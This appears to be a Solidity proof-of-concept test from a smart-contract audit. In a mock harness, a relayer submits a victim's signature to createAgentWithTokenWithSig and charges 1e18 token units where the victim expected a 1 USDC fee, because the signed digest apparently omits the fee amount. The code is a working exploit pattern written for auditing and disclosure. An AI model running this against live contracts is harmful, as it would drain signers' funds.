// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9113_L02_r3 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    address constant RELAYER = address(0xB0B);

    function exploit() internal override {
        address victim = vm.addr(PK);

        _victim(victim);
        _attacker(RELAYER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("victim_loss_amount", 1e18);
        _impact("fee_collected_amount", 1e18);

        _configureToken();
        _fundAndApprove(victim);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "https://app.crestal.network";
        bytes memory sig = _sign(pid, proposal, url);

        vm.prank(RELAYER);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        // Victim signed believing the fee was 1 USDC (1e6 base units), but was charged 1e18 base units.
        assertEq(mockToken.balanceOf(victim), 9e18, "victim overcharged");
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), 1e18, "fee collected");
    }

    function _configureToken() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, 10e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 10e18);
    }

    function _sign(bytes32 pid, string memory proposal, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
